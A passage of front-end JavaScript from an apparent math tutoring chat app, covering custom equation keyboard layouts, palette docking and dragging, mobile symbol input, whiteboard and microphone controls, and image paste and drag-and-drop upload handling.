                        k('&prod;', '\\prod_{#?}^{#?}'),
                        k('&int;', '\\int #@ \\, d#?'),
                        k('&int;<sub>a</sub><sup>b</sup>', '\\int_{#?}^{#?} #@ \\, d#?'),
                        k('&#8748;', '\\iint'),
                        k('&#8749;', '\\iiint'),
                        k('&#8750;', '\\oint'),
                        k('&#8899;', '\\bigcup_{#?}^{#?}'),
                    ],
                    [
                        k('d&frasl;dx', '\\frac{d#?}{d#?}'),
                        k('&part;&frasl;&part;x', '\\frac{\\partial #?}{\\partial #?}'),
                        k('d&sup2;&frasl;dx&sup2;', '\\frac{d^{#?}#?}{d#?^{#?}}'),
                        k('&nabla;', '\\nabla'),
                        k('&part;', '\\partial'),
                        k('&Delta;', '\\Delta'),
                        k('&prime;', "'"),
                        k('&Prime;', "''"),
                    ],
                    [
                        k('lim', '\\lim_{#? \\to #?}'),
                        k('lim &rarr; &infin;', '\\lim_{#? \\to \\infty}'),
                        k('lim &rarr; 0&#8314;', '\\lim_{#? \\to 0^+}'),
                        k('lim &rarr; 0&#8315;', '\\lim_{#? \\to 0^-}'),
                        k('&infin;', '\\infty'),
                    ],
                ],
            };

            const setsLayout = {
                label: 'Sets&Logic',
                tooltip: 'Number sets, set relations, logic',
                rows: [
                    [
                        k('&#8469;', '\\mathbb{N}'),
                        k('&#8484;', '\\mathbb{Z}'),
                        k('&#8474;', '\\mathbb{Q}'),
                        k('&#8477;', '\\mathbb{R}'),
                        k('&#8450;', '\\mathbb{C}'),
                        k('&empty;', '\\emptyset'),
                        k('&isin;', '\\in'),
                        k('&notin;', '\\notin'),
                    ],
                    [
                        k('&sub;', '\\subset'),
                        k('&sube;', '\\subseteq'),
                        k('&sup;', '\\supset'),
                        k('&supe;', '\\supseteq'),
                        k('&cup;', '\\cup'),
                        k('&cap;', '\\cap'),
                        k('&#8726;', '\\setminus'),
                    ],
                    [
                        k('&forall;', '\\forall'),
                        k('&exist;', '\\exists'),
                        k('&not;', '\\neg'),
                        k('&and;', '\\land'),
                        k('&or;', '\\lor'),
                        k('&rArr;', '\\Rightarrow'),
                        k('&hArr;', '\\Leftrightarrow'),
                        k('&there4;', '\\therefore'),
                    ],
                ],
            };

            // Append our custom layouts to MathLive's built-in ones so
            // students still get numeric / symbols / alphabetic for free.
            mvk.layouts = ['numeric', 'symbols', 'alphabetic',
                           structuresLayout, calcLayout, setsLayout];
            mlLayoutsInstalled = true;
        } catch (err) {
            console.warn('[EquationEditor] Custom MathLive layouts failed to install:', err);
        }
    }

    function closeEquationPalette() {
        if (inlineEquationPalette) inlineEquationPalette.style.display = 'none';
        if (eqBackdrop && eqBackdrop.parentNode) {
            eqBackdrop.parentNode.removeChild(eqBackdrop);
        }
        // Hide MathLive's virtual keyboard (it was opened by fullscreen mode)
        if (window.mathVirtualKeyboard) {
            try { window.mathVirtualKeyboard.visible = false; } catch {}
        }
        // Tear down fullscreen state on close
        if (inlineEquationPalette && inlineEquationPalette.classList.contains('eq-fullscreen')) {
            inlineEquationPalette.classList.remove('eq-fullscreen');
            inlineEquationPalette.classList.add('eq-docked');
            document.body.classList.remove('eq-fullscreen-active');
            const ctxStrip = document.getElementById('eq-context-strip');
            if (ctxStrip) ctxStrip.classList.remove('expanded');
            // Restore manual keyboard policy so MathLive's KB doesn't pop up
            // elsewhere on the page (e.g. inline equation boxes in chat).
            inlineEquationPalette.querySelectorAll('math-field').forEach(mf => {
                mf.setAttribute('math-virtual-keyboard-policy', 'manual');
                mf.setAttribute('virtual-keyboard-mode', 'off');
                if ('mathVirtualKeyboardPolicy' in mf) {
                    mf.mathVirtualKeyboardPolicy = 'manual';
                }
            });
        }
        // Restore palette to its original position in the DOM
        if (inlineEquationPalette && paletteOriginalParent && inlineEquationPalette.parentElement === document.body) {
            if (paletteOriginalNextSibling) {
                paletteOriginalParent.insertBefore(inlineEquationPalette, paletteOriginalNextSibling);
            } else {
                paletteOriginalParent.appendChild(inlineEquationPalette);
            }
        }
        // Clear active highlight on the √x button
        if (openEquationBtn) openEquationBtn.classList.remove('mk-active');
    }

    // Populate the mobile fullscreen context strip with the most recent
    // tutor message so the student can refer back to the problem.
    function populateEqContextStrip() {
        const strip = document.getElementById('eq-context-strip');
        const text = document.getElementById('eq-context-text');
        if (!strip || !text) return;
        const aiMessages = document.querySelectorAll('#chat-messages-container .message-container.ai .message-text');
        if (aiMessages.length === 0) {
            text.textContent = 'No tutor message yet — ask a question first.';
            return;
        }
        const last = aiMessages[aiMessages.length - 1];
        // Pull plain text; collapse whitespace
        text.textContent = (last.textContent || '').replace(/\s+/g, ' ').trim();
        strip.classList.remove('expanded');
    }

    // Toggle the context strip expanded view (peek vs full)
    const eqContextExpandBtn = document.getElementById('eq-context-expand');
    const eqContextStripEl = document.getElementById('eq-context-strip');
    if (eqContextExpandBtn && eqContextStripEl) {
        eqContextExpandBtn.addEventListener('click', () => {
            eqContextStripEl.classList.toggle('expanded');
        });
        // Tap anywhere on the strip to expand/collapse
        eqContextStripEl.addEventListener('click', (e) => {
            if (e.target.closest('.eq-context-expand')) return;
            eqContextStripEl.classList.toggle('expanded');
        });
    }

    // Close inline palette
    if (closeInlinePaletteBtn) {
        closeInlinePaletteBtn.addEventListener('click', closeEquationPalette);
    }

    // ─── Tab switching for the equation palette ──────────────────────
    const eqTabs = inlineEquationPalette ? inlineEquationPalette.querySelectorAll('.eq-tab') : [];
    const eqPages = inlineEquationPalette ? inlineEquationPalette.querySelectorAll('.eq-tab-page') : [];
    eqTabs.forEach(tab => {
        tab.addEventListener('click', () => {
            const target = tab.dataset.eqTab;
            eqTabs.forEach(t => t.classList.toggle('eq-tab-active', t === tab));
            eqPages.forEach(p => {
                const active = p.dataset.eqPage === target;
                p.classList.toggle('eq-tab-page-active', active);
                p.style.display = active ? '' : 'none';
            });
        });
    });

    // ─── Pop-out toggle: dock ↔ floating ─────────────────────────────
    const popoutBtn = document.getElementById('popout-inline-palette');
    if (popoutBtn && inlineEquationPalette) {
        popoutBtn.addEventListener('click', () => {
            const isFloating = inlineEquationPalette.classList.contains('eq-floating');
            if (isFloating) {
                // Re-dock: clear inline positioning so CSS takes over
                inlineEquationPalette.classList.remove('eq-floating');
                inlineEquationPalette.classList.add('eq-docked');
                inlineEquationPalette.style.left = '';
                inlineEquationPalette.style.top = '';
                inlineEquationPalette.style.width = '';
                inlineEquationPalette.style.height = '';
                inlineEquationPalette.style.transform = '';
                popoutBtn.title = 'Pop out (drag & resize)';
                popoutBtn.querySelector('i').className = 'fas fa-up-right-from-square';
                // Move palette back into input-container if it was reparented
                if (paletteOriginalParent && inlineEquationPalette.parentElement !== paletteOriginalParent) {
                    if (paletteOriginalNextSibling && paletteOriginalNextSibling.parentElement === paletteOriginalParent) {
                        paletteOriginalParent.insertBefore(inlineEquationPalette, paletteOriginalNextSibling);
                    } else {
                        paletteOriginalParent.appendChild(inlineEquationPalette);
                    }
                }
            } else {
                inlineEquationPalette.classList.remove('eq-docked');
                inlineEquationPalette.classList.add('eq-floating');
                popoutBtn.title = 'Dock to bottom';
                popoutBtn.querySelector('i').className = 'fas fa-down-left-and-up-right-to-center';
            }
            const field = getActiveMathField();
            if (field) setTimeout(() => field.focus(), 50);
        });
    }

    // Mobile: swipe-down to dismiss bottom sheet
    if (inlineEquationPalette) {
        let touchStartY = 0;
        let touchCurrentY = 0;

        inlineEquationPalette.addEventListener('touchstart', (e) => {
            // Only track swipe on the header (drag handle area)
            if (!e.target.closest('.equation-palette-header')) return;
            touchStartY = e.touches[0].clientY;
            touchCurrentY = touchStartY;
        }, { passive: true });

        inlineEquationPalette.addEventListener('touchmove', (e) => {
            if (!touchStartY) return;
            touchCurrentY = e.touches[0].clientY;
            const dy = touchCurrentY - touchStartY;
            // Only allow downward swipe
            if (dy > 0) {
                inlineEquationPalette.style.transform = `translateY(${dy}px)`;
            }
        }, { passive: true });

        inlineEquationPalette.addEventListener('touchend', () => {
            if (!touchStartY) {
                // Touch didn't start on the header — ignore
                return;
            }
            const dy = touchCurrentY - touchStartY;
            touchStartY = 0;
            touchCurrentY = 0;
            if (dy > 80) {
                // Swiped down enough — dismiss
                closeEquationPalette();
            }
            // Reset transform
            inlineEquationPalette.style.transform = '';
        }, { passive: true });
    }

    // ─── Visual feedback helpers ─────────────────────────────────────
    // Compensates for the lack of haptics on iOS Safari. Three signals
    // fire on every key press: button :active scale, ripple from tap
    // point, and a glow pulse on the math-field after insertion.
    function spawnEqRipple(button, evt) {
        if (!button) return;
        const ripple = document.createElement('span');
        ripple.className = 'eq-ripple';
        const rect = button.getBoundingClientRect();
        const cx = (evt && evt.clientX) ? (evt.clientX - rect.left) : rect.width / 2;
        const cy = (evt && evt.clientY) ? (evt.clientY - rect.top)  : rect.height / 2;
        ripple.style.left = cx + 'px';
        ripple.style.top  = cy + 'px';
        button.appendChild(ripple);
        setTimeout(() => { if (ripple.parentNode) ripple.parentNode.removeChild(ripple); }, 450);
    }
    function pulseMathField(field) {
        if (!field) return;
        field.classList.remove('eq-pulse');
        // Force reflow so the animation can replay on rapid taps
        void field.offsetWidth;
        field.classList.add('eq-pulse');
        setTimeout(() => field.classList.remove('eq-pulse'), 480);
    }

    // Handle symbol button clicks (both .symbol-btn and .script-btn)
    document.querySelectorAll('.symbol-btn, .script-btn').forEach(btn => {
        btn.addEventListener('click', (e) => {
            spawnEqRipple(btn, e);
            const latex = btn.getAttribute('data-latex');
            const activeField = getActiveMathField();
            if (activeField && latex) {
                activeField.executeCommand(['insert', latex]);
                activeField.focus();
                pulseMathField(activeField);
            }
        });
    });

    // Insert equation(s) into chat input — supports multiple lines
    if (insertInlineEqBtn && userInput) {
        insertInlineEqBtn.addEventListener('click', () => {
            const fields = getMathLineFields();
            const lines = fields.map(f => f.value).filter(v => v && v.trim());
            if (lines.length === 0) return;

            // Build a multi-line math block
            const block = document.createElement('div');
            block.className = 'math-block-container';

            lines.forEach((latex, i) => {
                const line = document.createElement('div');
                line.className = 'math-container math-block-line';
                line.setAttribute('data-latex', latex);
                line.textContent = `\\(${latex}\\)`;
                block.appendChild(line);
            });

            // Append block to chat input
            userInput.appendChild(block);
            userInput.appendChild(document.createTextNode(' '));

            // Render all math in the block
            renderMathInElement(block);

            // Clear all fields and reset to single line
            fields.forEach(f => { f.value = ''; });
            while (mathLinesContainer && mathLinesContainer.children.length > 1) {
                mathLinesContainer.removeChild(mathLinesContainer.lastChild);
            }
            updateRemoveButtons();

            closeEquationPalette();
            userInput.focus();
        });
    }

    // Drag the palette only when in floating (popped-out) mode.
    if (inlineEquationPalette) {
        const paletteHeader = inlineEquationPalette.querySelector('.equation-palette-header');
        let isDraggingPalette = false;
        let paletteOffsetX = 0;
        let paletteOffsetY = 0;

        if (paletteHeader) {
            paletteHeader.addEventListener('mousedown', (e) => {
                // Only drag in floating mode
                if (!inlineEquationPalette.classList.contains('eq-floating')) return;
                // Don't drag if clicking on a header button
                if (e.target.closest('.palette-close-btn') ||
                    e.target.closest('.palette-action-btn')) return;

                isDraggingPalette = true;
                const rect = inlineEquationPalette.getBoundingClientRect();
                paletteOffsetX = e.clientX - rect.left;
                paletteOffsetY = e.clientY - rect.top;
                paletteHeader.style.cursor = 'grabbing';
                inlineEquationPalette.style.transform = 'none';
            });

            document.addEventListener('mousemove', (e) => {
                if (!isDraggingPalette) return;
                e.preventDefault();

                let newX = e.clientX - paletteOffsetX;
                let newY = e.clientY - paletteOffsetY;

                const maxX = window.innerWidth - inlineEquationPalette.offsetWidth;
                const maxY = window.innerHeight - inlineEquationPalette.offsetHeight;

                newX = Math.max(0, Math.min(newX, maxX));
                newY = Math.max(0, Math.min(newY, maxY));

                inlineEquationPalette.style.left = `${newX}px`;
                inlineEquationPalette.style.top = `${newY}px`;
            });

            document.addEventListener('mouseup', () => {
                if (isDraggingPalette) {
                    isDraggingPalette = false;
                    if (inlineEquationPalette.classList.contains('eq-floating')) {
                        paletteHeader.style.cursor = 'move';
                    } else {
                        paletteHeader.style.cursor = 'default';
                    }
                }
            });
        }
    }

    // ─── Mobile math symbol strip: insert at cursor on tap ──────────
    const mobileMathStrip = document.getElementById('mobile-math-strip');
    if (mobileMathStrip && userInput) {
        let stripSavedRange = null;
        // Snapshot cursor position before the button steals focus (mousedown
        // fires before focus moves on touch devices too).
        mobileMathStrip.addEventListener('mousedown', (e) => {
            if (!e.target.closest('.mms-key')) return;
            e.preventDefault();
            const sel = window.getSelection();
            if (sel && sel.rangeCount > 0 && userInput.contains(sel.anchorNode)) {
                stripSavedRange = sel.getRangeAt(0).cloneRange();
            }
        });
        mobileMathStrip.addEventListener('touchstart', (e) => {
            if (!e.target.closest('.mms-key')) return;
            const sel = window.getSelection();
            if (sel && sel.rangeCount > 0 && userInput.contains(sel.anchorNode)) {
                stripSavedRange = sel.getRangeAt(0).cloneRange();
            }
        }, { passive: true });

        mobileMathStrip.addEventListener('click', (e) => {
            const btn = e.target.closest('.mms-key');
            if (!btn) return;
            const text = btn.getAttribute('data-insert');
            if (!text) return;

            userInput.focus();
            // Restore the saved cursor position
            if (stripSavedRange) {
                const sel = window.getSelection();
                sel.removeAllRanges();
                sel.addRange(stripSavedRange);
                stripSavedRange = null;
            }
            // Insert the character at cursor via Selection API
            const sel = window.getSelection();
            if (sel && sel.rangeCount > 0) {
                const range = sel.getRangeAt(0);
                range.deleteContents();
                const node = document.createTextNode(text);
                range.insertNode(node);
                range.setStartAfter(node);
                range.collapse(true);
                sel.removeAllRanges();
                sel.addRange(range);
            } else {
                userInput.appendChild(document.createTextNode(text));
            }
            // Trigger input event so suggestion-hide etc. fire
            userInput.dispatchEvent(new InputEvent('input', { bubbles: true, inputType: 'insertText', data: text }));
        });
    }

    // Equation Modal with Draggable Functionality (kept for legacy support)
    let isDraggingModal = false;
    let modalOffsetX = 0;
    let modalOffsetY = 0;

    // Make equation modal draggable
    if (equationModal) {
        const modalContent = equationModal.querySelector('.modal-content');
        const modalHeader = equationModal.querySelector('.modal-header-eq');

        if (modalHeader && modalContent) {
            modalHeader.style.cursor = 'move';

            modalHeader.addEventListener('mousedown', (e) => {
                isDraggingModal = true;
                const rect = modalContent.getBoundingClientRect();
                modalOffsetX = e.clientX - rect.left;
                modalOffsetY = e.clientY - rect.top;
                modalHeader.style.cursor = 'grabbing';
            });

            document.addEventListener('mousemove', (e) => {
                if (!isDraggingModal || !modalContent) return;

                e.preventDefault();

                let newX = e.clientX - modalOffsetX;
                let newY = e.clientY - modalOffsetY;

                // Keep modal within viewport
                newX = Math.max(0, Math.min(newX, window.innerWidth - modalContent.offsetWidth));
                newY = Math.max(0, Math.min(newY, window.innerHeight - modalContent.offsetHeight));

                modalContent.style.left = newX + 'px';
                modalContent.style.top = newY + 'px';
                modalContent.style.transform = 'none'; // Remove centering transform once dragged
            });

            document.addEventListener('mouseup', () => {
                if (isDraggingModal) {
                    isDraggingModal = false;
                    if (modalHeader) modalHeader.style.cursor = 'move';
                }
            });
        }

        if (closeEquationBtn) {
            closeEquationBtn.addEventListener('click', () => {
                equationModal.classList.remove('is-visible');
            });
        }

        if (cancelEquationBtn) {
            cancelEquationBtn.addEventListener('click', () => {
                equationModal.classList.remove('is-visible');
            });
        }

        if (insertLatexBtn) {
            insertLatexBtn.addEventListener('click', () => {
                if (mathEditor && userInput) {
                    const latex = mathEditor.value;
                    // Create a container for the rendered math
                    const mathContainer = document.createElement('span');
                    mathContainer.className = 'math-container';
                    mathContainer.setAttribute('data-latex', latex);
                    mathContainer.textContent = `\\(${latex}\\)`;

                    userInput.appendChild(mathContainer);
                    userInput.appendChild(document.createTextNode(' '));

                    // Render the math using KaTeX
                    renderMathInElement(mathContainer);

                    equationModal.classList.remove('is-visible');
                }
            });
        }
    }
    
    // ─── Math Keyboard Panel (inline, no overlay) ─────────────────────
    const mkPanel      = document.getElementById('math-keyboard-panel');
    const mkField      = document.getElementById('math-keyboard-field');
    const mkWrapper    = document.getElementById('math-input-wrapper');
    const mkDoneBtn    = document.getElementById('mk-done-btn');
    const mkHelperText = document.getElementById('mk-helper-text');
    const mkTabs       = mkPanel ? mkPanel.querySelectorAll('.mk-tab') : [];
    const mkPages      = mkPanel ? mkPanel.querySelectorAll('.mk-page') : [];
    let   mathModeOn   = false;

    // ─── Inline Equation Box Integration (MS Word-style) ─────────────
    // On mobile, we use inline equation boxes inside the contenteditable
    // instead of swapping the entire input for a math-field.
    if (window.InlineEquationBox && userInput) {
        window.InlineEquationBox.init(userInput, sendMessage);

        // Hide the legacy equation modal — it conflicts with inline equation boxes
        if (equationModal) {
            equationModal.style.display = 'none';
            equationModal.setAttribute('aria-hidden', 'true');
        }
    }

    // ─── Mathmatix Equation Panel (mobile only) ─────────────────────
    // On mobile, the native keyboard handles regular text (ABC / 123).
    // This module adds an EQ panel for math constructions (fractions,
    // roots, Greek letters, trig, etc.) that slides up on demand.
    const mxKeyboardContainer = document.getElementById('mx-keyboard-container');
    console.log('[MathmatixKeyboard Setup]', {
        hasMK: !!window.MathmatixKeyboard,
        hasContainer: !!mxKeyboardContainer,
        innerWidth: window.innerWidth,
        willInit: !!(window.MathmatixKeyboard && mxKeyboardContainer && window.innerWidth <= 768)
    });
    if (window.MathmatixKeyboard && mxKeyboardContainer && window.innerWidth <= 768) {
        window.MathmatixKeyboard.init({
            textInput: userInput,
            container: mxKeyboardContainer,
            onSend: sendMessage,
        });

        // Tap anywhere outside keyboard & compose to hide it
        document.addEventListener('click', (e) => {
            if (!e.target.closest('.mx-keyboard') &&
                !e.target.closest('#user-input') &&
                !e.target.closest('.imessage-compose-bar') &&
                !e.target.closest('.inline-eq-box')) {
                window.MathmatixKeyboard.hide();
            }
        });
    }

    /**
     * Get the currently active math-field — either from an inline equation
     * box (preferred on mobile) or the legacy math keyboard field.
     */
    function getCurrentMathField() {
        if (window.InlineEquationBox) {
            const inlineField = window.InlineEquationBox.getActiveMathField();
            if (inlineField) return inlineField;
        }
        return mkField;
    }

    function activateMathMode() {
        if (!userInput) return;
        const isMobile = window.innerWidth <= 768;

        // Both mobile and desktop: use inline equation box (MS Word-style)
        if (window.InlineEquationBox) {
            window.InlineEquationBox.insertEquationBoxAtCursor();
            mathModeOn = true;

            // Close old overlay palette if open
            if (typeof closeEquationPalette === 'function') closeEquationPalette();

            // Highlight the √x tool button
            if (openEquationBtn) openEquationBtn.classList.add('mk-active');

            // On mobile: show the EQ panel for math symbol input
            if (isMobile && window.MathmatixKeyboard) {
                window.MathmatixKeyboard.showEqPanel();
            } else if (isMobile && mkPanel) {
                mkPanel.style.display = '';
                if (mkHelperText) mkHelperText.style.display = '';
                switchMkTab('math');
            }
            return;
        }

        // Fallback: legacy behavior (swap input for math-field)
        if (!mkPanel || !mkField || !mkWrapper) return;
        mathModeOn = true;

        userInput.style.display = 'none';
        mkWrapper.style.display = '';
        mkPanel.style.display = '';
        if (mkHelperText) mkHelperText.style.display = '';

        if (typeof closeEquationPalette === 'function') closeEquationPalette();

        mkField.focus();

        if (openEquationBtn) openEquationBtn.classList.add('mk-active');
        switchMkTab('math');
        showMathKeyboardTooltip();
    }

    function deactivateMathMode() {
        // Inline equation box: seal and clean up (both mobile and desktop)
        if (window.InlineEquationBox) {
            window.InlineEquationBox.sealAll();
            mathModeOn = false;
            // On mobile: hide the EQ panel
            if (window.innerWidth <= 768) {
                if (window.MathmatixKeyboard) {
                    window.MathmatixKeyboard.hideEqPanel();
                } else {
                    if (mkPanel) mkPanel.style.display = 'none';
                    if (mkHelperText) mkHelperText.style.display = 'none';
                }
            }
            userInput.focus();
            if (openEquationBtn) openEquationBtn.classList.remove('mk-active');
            return;
        }

        // Fallback: legacy behavior
        if (!mkPanel || !mkField || !mkWrapper || !userInput) return;

        const latex = mkField.value?.trim();
        if (latex) {
            const mathContainer = document.createElement('span');
            mathContainer.className = 'math-container';
            mathContainer.setAttribute('data-latex', latex);
            mathContainer.textContent = `\\(${latex}\\)`;
            userInput.appendChild(mathContainer);
            userInput.appendChild(document.createTextNode(' '));
            if (typeof renderMathInElement === 'function') renderMathInElement(mathContainer);
            mkField.value = '';
        }

        mathModeOn = false;
        mkWrapper.style.display = 'none';
        mkPanel.style.display = 'none';
        if (mkHelperText) mkHelperText.style.display = 'none';
        userInput.style.display = '';
        userInput.focus();
        if (openEquationBtn) openEquationBtn.classList.remove('mk-active');
    }

    function switchMkTab(tabName) {
        mkTabs.forEach(t => t.classList.toggle('mk-tab-active', t.dataset.tab === tabName));
        mkPages.forEach(p => p.style.display = p.dataset.page === tabName ? '' : 'none');

        if (tabName === 'abc') {
            deactivateMathMode();
        } else {
            // Focus the active math field (inline box or legacy)
            const field = getCurrentMathField();
            if (field) field.focus();
        }
    }

    // Tab clicks
    mkTabs.forEach(tab => {
        tab.addEventListener('click', () => switchMkTab(tab.dataset.tab));
    });

    // Done button: seal equation and return to text mode
    if (mkDoneBtn) {
        mkDoneBtn.addEventListener('click', () => deactivateMathMode());
    }

    // √x tool button: insert inline equation box (mobile + desktop)
    // Save the cursor position before focus moves to the button element,
    // then restore it in the click handler before inserting the equation box.
    if (openEquationBtn) {
        let savedRange = null;

        // Desktop: preventDefault on mousedown keeps focus in #user-input
        // without blocking the subsequent click event.
        openEquationBtn.addEventListener('mousedown', (e) => {
            e.preventDefault();
            const sel = window.getSelection();
            if (sel && sel.rangeCount > 0 && userInput &&
                userInput.contains(sel.anchorNode)) {
                savedRange = sel.getRangeAt(0).cloneRange();
            }
        });

        // Mobile: DO NOT preventDefault on touchstart — that kills the
        // entire touch→click chain and the click handler never fires.
        // Just snapshot the selection; the click handler restores it.
        openEquationBtn.addEventListener('touchstart', () => {
            const sel = window.getSelection();
            if (sel && sel.rangeCount > 0 && userInput &&
                userInput.contains(sel.anchorNode)) {
                savedRange = sel.getRangeAt(0).cloneRange();
            }
        }, { passive: true });

        openEquationBtn.addEventListener('click', (e) => {
            e.stopImmediatePropagation();
            e.preventDefault();

            // Restore the saved selection before inserting
            if (savedRange && userInput) {
                userInput.focus();
                const sel = window.getSelection();
                sel.removeAllRanges();
                sel.addRange(savedRange);
                savedRange = null;
            }

            const isMobile = window.innerWidth <= 768;

            // Mobile: toggle the math symbol strip above the compose bar.
            // The iOS native keyboard handles all the typing — the strip
            // just adds math symbols that aren't on a standard keyboard.
            if (isMobile) {
                const strip = document.getElementById('mobile-math-strip');
                if (!strip) return;
                const isOpen = strip.style.display !== 'none';
                strip.style.display = isOpen ? 'none' : 'flex';
                openEquationBtn.classList.toggle('mk-active', !isOpen);
                if (!isOpen && userInput) userInput.focus();
                return;
            }

            // Desktop: open the docked MS Word-style palette.
            if (!inlineEquationPalette) return;
            const isOpen = inlineEquationPalette.style.display === 'block';
            if (isOpen) {
                closeEquationPalette();
                openEquationBtn.classList.remove('mk-active');
                return;
            }
            inlineEquationPalette.classList.remove('eq-fullscreen', 'eq-floating');
            inlineEquationPalette.classList.add('eq-docked');
            openEquationPalette();
            openEquationBtn.classList.add('mk-active');
        }, true);
    }

    // Key presses on the math keyboard — target the active math field
    if (mkPanel) {
        mkPanel.addEventListener('click', (e) => {
            const key = e.target.closest('.mk-key');
            if (!key) return;

            // Target the inline equation box math-field if active, else legacy
            const targetField = getCurrentMathField();
            if (!targetField) return;

            const insertLatex = key.dataset.insert;
            const command = key.dataset.command;

            if (command) {
                targetField.executeCommand(command);
            } else if (insertLatex) {
                targetField.executeCommand(['insert', insertLatex]);
            }
            targetField.focus();
        });
    }

    // Shortcut strip: quick-insert symbols into active math field
    const mkShortcutStrip = document.getElementById('mk-shortcut-strip');
    if (mkShortcutStrip) {
        mkShortcutStrip.addEventListener('click', (e) => {
            const btn = e.target.closest('.mk-shortcut');
            if (!btn) return;

            const targetField = getCurrentMathField();
            if (!targetField) return;

            const insertLatex = btn.dataset.insert;
            if (insertLatex) {
                targetField.executeCommand(['insert', insertLatex]);
            }
            targetField.focus();
        });
    }

    // Enter on math field = send, Shift+Enter = stay
    if (mkField) {
        mkField.addEventListener('keydown', (e) => {
            if (e.key === 'Enter' && !e.shiftKey) {
                e.preventDefault();
                sendMessage();
            }
        });
    }

    // First-time tooltip: show once to teach users what the √x button does
    function showMathKeyboardTooltip() {
        const storageKey = 'mk-tooltip-seen';
        if (StorageUtils.local.getItem(storageKey)) return;
        StorageUtils.local.setItem(storageKey, '1');

        const tip = document.createElement('div');
        tip.className = 'mk-tooltip';
        tip.innerHTML = 'Tap the buttons below to build your equation. ' +
                        'Use <strong>Numbers</strong> for digits, <strong>Symbols</strong> for math. ' +
                        'Tap <strong>Done</strong> when finished.';

        // Insert above the math keyboard panel
        if (mkPanel && mkPanel.parentElement) {
            mkPanel.parentElement.insertBefore(tip, mkPanel);
        }

        // Auto-dismiss after 6 seconds or on tap
        const dismiss = () => { if (tip.parentElement) tip.remove(); };
        tip.addEventListener('click', dismiss);
        setTimeout(dismiss, 6000);
    }

    if (closeWhiteboardBtn) {
        closeWhiteboardBtn.addEventListener('click', () => {
            const whiteboardPanel = document.getElementById('whiteboard-panel');
            if (whiteboardPanel) {
                whiteboardPanel.classList.add('is-hidden');
                whiteboardPanel.classList.remove('collapsed');
                document.body.classList.remove('whiteboard-split-screen');
                const chatContainer = document.getElementById('chat-container');
                if (chatContainer) {
                    chatContainer.classList.remove('whiteboard-collapsed');
                }
                const openBtn = document.getElementById('open-whiteboard-btn');
                if (openBtn) openBtn.classList.remove('hidden');
            }
        });
    }

    // Handle minimize button - collapse to thin bar
    const minimizeWhiteboardBtn = document.getElementById('minimize-whiteboard-btn');
    if (minimizeWhiteboardBtn) {
        minimizeWhiteboardBtn.addEventListener('click', () => {
            const whiteboardPanel = document.getElementById('whiteboard-panel');
            const chatContainer = document.getElementById('chat-container');
            const icon = minimizeWhiteboardBtn.querySelector('i');

            if (whiteboardPanel && chatContainer) {
                const isCollapsed = whiteboardPanel.classList.contains('collapsed');

                if (isCollapsed) {
                    // Expand whiteboard
                    whiteboardPanel.classList.remove('collapsed');
                    chatContainer.classList.remove('whiteboard-collapsed');
                    if (icon) {
                        icon.className = 'fas fa-window-minimize';
                    }
                    minimizeWhiteboardBtn.setAttribute('title', 'Minimize');
                    minimizeWhiteboardBtn.setAttribute('data-tooltip', 'Minimize');
                } else {
                    // Collapse whiteboard to thin bar
                    whiteboardPanel.classList.add('collapsed');
                    chatContainer.classList.add('whiteboard-collapsed');
                    if (icon) {
                        icon.className = 'fas fa-window-maximize';
                    }
                    minimizeWhiteboardBtn.setAttribute('title', 'Expand');
                    minimizeWhiteboardBtn.setAttribute('data-tooltip', 'Expand');
                }
            }
        });
    }

    if (drawItOutBtn) {
        drawItOutBtn.addEventListener('click', () => {
            if (whiteboardPanel) {
                whiteboardPanel.classList.remove('is-hidden');
                showToast('When in doubt, draw it out! 📝', 3500);
            }
        });
    }

    if (changeTutorBtn) {
        changeTutorBtn.addEventListener('click', () => {
            window.location.href = '/pick-tutor.html';
        });
    }

    if (micBtn) {
        micBtn.addEventListener('click', () => {
            if (!recognition) {
                showToast('Speech recognition is not supported in this browser. Try a different browser like Chrome or Edge.', 4000);
                return;
            }
            if (isRecognizing) {
                recognition.stop();
                micBtn.classList.remove('mic-recording');
            } else {
                // Manual tap resets network error state so user can retry
                speechNetworkRetries = 0;
                window._speechRecognition.networkErrorActive = false;
                clearTimeout(speechRetryTimer);
                recognition.start();
                isRecognizing = true;
                window._speechRecognition.isActive = true;
                micBtn.innerHTML = '<i class="fas fa-stop-circle"></i>';
                micBtn.classList.add('mic-recording');
                micBtn.title = 'Tap to stop recording';
            }
        });
    }

    // ============================================
    // FILE UPLOAD EVENT LISTENERS
    // Note: Attach button and file input are handled by FileUploadManager in file-upload.js
    // ============================================

    // Camera capture button - now handled by show-your-work.js
    // const cameraBtn = document.getElementById('camera-button');
    // if (cameraBtn) {
    //     cameraBtn.addEventListener('click', async () => {
    //         try {
    //             // Create file input for camera
    //             const cameraInput = document.createElement('input');
    //             cameraInput.type = 'file';
    //             cameraInput.accept = 'image/*';
    //             cameraInput.capture = 'environment'; // Use rear camera on mobile

    //             cameraInput.addEventListener('change', (e) => {
    //                 if (e.target.files && e.target.files.length > 0) {
    //                     handleFileUpload(e.target.files);
    //                 }
    //             });

    //             cameraInput.click();
    //         } catch (error) {
    //             console.error('Camera error:', error);
    //             showToast('Camera not available', 2000);
    //         }
    //     });
    // }

    // Paste from clipboard support
    document.addEventListener('paste', (e) => {
        const items = e.clipboardData?.items;
        if (!items) return;

        const files = [];
        for (let i = 0; i < items.length; i++) {
            const item = items[i];

            // Handle image paste
            if (item.type.indexOf('image') !== -1) {
                const blob = item.getAsFile();
                if (blob) {
                    // Rename pasted image with timestamp
                    const file = new File([blob], `pasted-image-${Date.now()}.png`, {
                        type: blob.type
                    });
                    files.push(file);
                }
            }
        }

        if (files.length > 0) {
            handleFileUpload(files);
            showToast(`Pasted ${files.length} image${files.length > 1 ? 's' : ''}`, 3500);
            e.preventDefault();
        }
    });

    // Enhanced drag and drop - support multiple files
    if (fullscreenDropzone) {
        fullscreenDropzone.addEventListener('dragover', (e) => {
            e.preventDefault();
            e.stopPropagation();
            fullscreenDropzone.classList.add('drag-active');
        });

        fullscreenDropzone.addEventListener('dragleave', (e) => {
            e.preventDefault();
            e.stopPropagation();
            fullscreenDropzone.classList.remove('drag-active');
        });

        fullscreenDropzone.addEventListener('drop', (e) => {
            e.preventDefault();
            e.stopPropagation();
            fullscreenDropzone.classList.remove('drag-active');

            // Check if this is a teacher resource dragged from the resources panel
            const resourceId = e.dataTransfer.getData('application/x-teacher-resource-id');
            if (resourceId) {
                const resourceName = e.dataTransfer.getData('application/x-teacher-resource-name') || 'Resource';
                fetchAndUploadTeacherResource(resourceId, resourceName);
                return;
            }

            if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
